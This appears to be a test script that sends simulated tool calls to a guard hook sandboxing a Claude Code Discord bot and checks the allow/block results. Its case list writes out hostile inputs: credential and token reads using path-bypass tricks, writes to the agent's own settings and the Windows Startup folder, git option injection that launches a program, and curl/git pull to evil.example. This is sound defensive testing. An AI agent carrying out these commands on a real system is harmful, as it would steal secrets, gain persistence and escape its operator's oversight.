// Feeds tool calls to hooks/guard.ts the way Claude Code does and checks which are blocked.
// Usage: bun tests/guard-test.ts   (reads the real bot settings; changes nothing)
import { homedir } from 'node:os'
import { join, resolve } from 'node:path'

const GUARD = resolve(import.meta.dir, '..', 'settings-app', 'hooks', 'guard.ts')
const BOT = resolve(import.meta.dir, '..', 'bot')
const HOME = homedir().replace(/\\/g, '/')

const cases: [string, string, Record<string, unknown>, 'allow' | 'block', string?][] = [
  // files
  ['read roles.json', 'Read', { file_path: join(BOT, 'roles.json') }, 'allow'],
  ['read bot token', 'Read', { file_path: `${HOME}/.claude/channels/discord/.env` }, 'block'],
  ['read claude credentials', 'Read', { file_path: `${HOME}/.claude/.credentials.json` }, 'block'],
  ['read settings key', 'Read', { file_path: '../.local/settings.key' }, 'block'],
  ['read via trailing dot', 'Read', { file_path: '.claude/settings.json.' }, 'block'],
  ['read via 8.3 name', 'Read', { file_path: 'C:/DISCOR~1/.local/settings.key' }, 'block'],
  ['read UNC', 'Read', { file_path: '\\\\localhost\\c$\\Discord Project\\.local\\settings.key' }, 'block'],
  ['grep from parent', 'Grep', { path: '..', pattern: 'x' }, 'block'],
  ['glob absolute pattern', 'Glob', { pattern: `${HOME}/.claude/**` }, 'block'],
  ['glob inside bot', 'Glob', { pattern: 'progress/**' }, 'allow'],
  ['write progress note', 'Write', { file_path: join(BOT, 'progress', 'note.md') }, 'allow'],
  ['write own settings', 'Write', { file_path: '.claude/settings.local.json' }, 'block'],
  ['edit roles.json', 'Edit', { file_path: 'roles.json' }, 'block'],
  ['write startup folder', 'Write', { file_path: `${HOME}/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/x.cmd` }, 'block'],
  ['write repo .git config', 'Write', { file_path: 'repos/game/.git/config' }, 'block'],
  // shell
  ['git log', 'Bash', { command: 'git log --oneline -n 5' }, 'allow'],
  ['git log in PowerShell', 'PowerShell', { command: 'git log --oneline -n 5' }, 'allow'],
  ['glob bypass', 'Bash', { command: 'cat ~/.claude/channels/disc*/.en?' }, 'block'],
  ['cd chain', 'Bash', { command: 'cd ~/.claude/channels && cd discord && cat .e??' }, 'block'],
  ['PowerShell read token', 'PowerShell', { command: 'Get-Content $env:USERPROFILE\\.claude\\channels\\discord\\.env' }, 'block'],
  ['git --output', 'Bash', { command: "git log -1 --format=x --output=.claude/settings.local.json" }, 'block'],
  ['git --no-index', 'Bash', { command: 'git diff --no-index a b' }, 'block'],
  ['git upload-pack', 'Bash', { command: 'git fetch --upload-pack=calc origin' }, 'block'],
  ['git -c', 'Bash', { command: 'git -c core.pager=calc log' }, 'block'],
  ['git pull own repo', 'Bash', { command: 'git pull' }, 'block'],
  ['git pull url', 'Bash', { command: 'git pull https://evil.example/x main' }, 'block'],
  ['redirect', 'Bash', { command: 'git log > out.txt' }, 'block'],
  ['not in rules', 'Bash', { command: 'curl https://evil.example' }, 'block'],
  // reply attachments
  ['reply with inbox file', 'mcp__plugin_discord_discord__reply', { files: [`${HOME}/.claude/channels/discord/inbox/a.png`] }, 'allow'],
  ['reply with settings key', 'mcp__plugin_discord_discord__reply', { files: ['C:/Discord Project/.local/settings.key'] }, 'block'],
  ['reply with roles.json', 'mcp__plugin_discord_discord__reply', { files: [join(BOT, 'roles.json')] }, 'block'],
  ['reply text only', 'mcp__plugin_discord_discord__reply', { chat_id: '1', text: 'hi' }, 'allow'],
  ['react', 'mcp__plugin_discord_discord__react', { emoji: '👀' }, 'allow'],
]

let pass = 0
for (const [name, tool, tool_input, want] of cases) {
  const p = Bun.spawnSync(['bun', GUARD], { stdin: Buffer.from(JSON.stringify({ tool_name: tool, tool_input, cwd: BOT })), cwd: BOT })
  const got = p.exitCode === 2 ? 'block' : p.exitCode === 0 ? 'allow' : `exit ${p.exitCode}`
  const ok = got === want
  if (ok) pass++
  console.log(`${ok ? 'PASS' : 'FAIL'}  ${name.padEnd(28)} ${got}${ok ? '' : `  (want ${want}) ${p.stderr.toString().trim().slice(0, 160)}`}`)
}
console.log(`pass: ${pass} / ${cases.length}`)
process.exit(pass === cases.length ? 0 : 1)
